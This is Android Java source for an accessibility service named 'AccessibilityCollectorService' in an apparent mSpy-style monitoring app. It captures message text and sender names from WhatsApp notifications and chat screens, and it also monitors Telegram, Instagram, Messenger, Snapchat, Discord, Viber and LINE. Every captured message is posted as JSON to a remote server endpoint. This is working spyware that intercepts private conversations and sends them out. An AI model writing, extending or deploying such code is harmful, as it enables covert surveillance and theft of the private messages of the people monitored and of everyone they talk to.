package com.mspy.collector.services;

import android.accessibilityservice.AccessibilityService;
import android.os.Handler;
import android.os.Looper;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.widget.Toast;
import com.google.gson.JsonObject;
import com.mspy.collector.api.ApiClient;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class AccessibilityCollectorService extends AccessibilityService {
    private ApiClient apiClient;
    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    private final Handler mainHandler = new Handler(Looper.getMainLooper());
    private static final Set<String> sentMessagesCache = new HashSet<>();

    private void showToast(final String message) {
        mainHandler.post(() -> Toast.makeText(getApplicationContext(), message, Toast.LENGTH_SHORT).show());
    }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        apiClient = new ApiClient(this);
        showToast("♿ Acessibilidade Conectada!");
    }
    
    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null || event.getPackageName() == null) return;
        
        String pkg = event.getPackageName().toString();
        if (!isMonitored(pkg)) return;

        // 1. Notificações do WhatsApp / Apps
        if (event.getEventType() == AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED) {
            if (!event.getText().isEmpty()) {
                CharSequence text = event.getText().get(0);
                if (text != null && !text.toString().trim().isEmpty()) {
                    String sender = extractSender(event);
                    String msg = text.toString().trim();
                    sendAppMessage(pkg, sender, msg);
                }
            }
            return;
        }
        
        // 2. Mudanças na tela do chat (WhatsApp conversando ativamente - balões de mensagem finalizados)
        AccessibilityNodeInfo source = event.getSource();
        if (source != null) {
            try {
                List<AccessibilityNodeInfo> messageNodes = source.findAccessibilityNodeInfosByViewId("com.whatsapp:id/message_text");
                if (messageNodes != null && !messageNodes.isEmpty()) {
                    for (AccessibilityNodeInfo node : messageNodes) {
                        if (node != null && node.getText() != null) {
                            String msg = node.getText().toString().trim();
                            if (!msg.isEmpty() && msg.length() > 1) {
                                String sender = extractSender(event);
                                sendAppMessage(pkg, sender, msg);
                            }
                        }
                    }
                }
            } catch (Exception ignored) {
            }
        }
    }

    private void sendAppMessage(String pkg, String sender, String messageText) {
        if (messageText == null || messageText.trim().length() < 2) return;

        // Evita duplicatas e captura de keystrokes parciais
        String cacheKey = sender + ":" + messageText;
        synchronized (sentMessagesCache) {
            if (sentMessagesCache.contains(cacheKey)) {
                return;
            }
            if (sentMessagesCache.size() > 300) {
                sentMessagesCache.clear();
            }
            sentMessagesCache.add(cacheKey);
        }

        showToast("📤 WhatsApp: " + messageText);
        JsonObject payload = new JsonObject();
        payload.addProperty("app_name", appName(pkg));
        payload.addProperty("package_name", pkg);
        payload.addProperty("contact_name", sender);
        payload.addProperty("sender", sender);
        payload.addProperty("text_content", messageText);
        payload.addProperty("timestamp", System.currentTimeMillis());
        payload.addProperty("direction", "incoming");
        
        android.util.Log.d("MSPY", "Capturada mensagem de " + appName(pkg) + " (" + sender + "): " + messageText);
        executor.execute(() -> {
            boolean sent = apiClient.sendData("/data/apps", payload);
            if (sent) {
                showToast("✅ Enviado ao Servidor!");
            } else {
                showToast("❌ Erro ao Enviar");
            }
        });
    }
    
    private String extractSender(AccessibilityEvent event) {
        if (event == null) return "Desconhecido";
        
        if (!event.getText().isEmpty() && event.getText().size() > 1) {
            CharSequence first = event.getText().get(0);
            if (first != null && !first.toString().trim().isEmpty()) {
                String val = first.toString().trim();
                if (!val.equals("Online") && !val.contains("visto por último") && !val.contains("digitando...")) {
                    return val;
                }
            }
        }
        
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root != null) {
            try {
                List<AccessibilityNodeInfo> nodes = root.findAccessibilityNodeInfosByViewId("com.whatsapp:id/conversation_contact_name");
                if (nodes != null && !nodes.isEmpty() && nodes.get(0).getText() != null) {
                    String name = nodes.get(0).getText().toString().trim();
                    if (!name.isEmpty()) return name;
                }
            } catch (Exception ignored) {
            }
        }
        
        return "Desconhecido";
    }
    
    private boolean isMonitored(String pkg) {
        if (pkg == null) return false;
        String lower = pkg.toLowerCase();
        return lower.contains("whatsapp") ||
               lower.contains("telegram") ||
               lower.contains("instagram") ||
               lower.contains("messenger") ||
               lower.contains("snapchat") ||
               lower.contains("discord") ||
               lower.contains("viber") ||
               lower.contains("line");
    }
    
    private String appName(String pkg) {
        if (pkg == null) return "Unknown";
        String lower = pkg.toLowerCase();
        if (lower.contains("whatsapp")) return "WhatsApp";
        if (lower.contains("telegram")) return "Telegram";
        if (lower.contains("instagram")) return "Instagram";
        if (lower.contains("messenger") || lower.contains("facebook.orca")) return "Facebook";
        if (lower.contains("snapchat")) return "Snapchat";
        if (lower.contains("discord")) return "Discord";
        if (lower.contains("viber")) return "Viber";
        if (lower.contains("line")) return "LINE";
        return pkg;
    }
    
    @Override
    public void onInterrupt() {}

    @Override
    public void onDestroy() {
        if (executor != null && !executor.isShutdown()) {
            executor.shutdown();
        }
        super.onDestroy();
    }
}
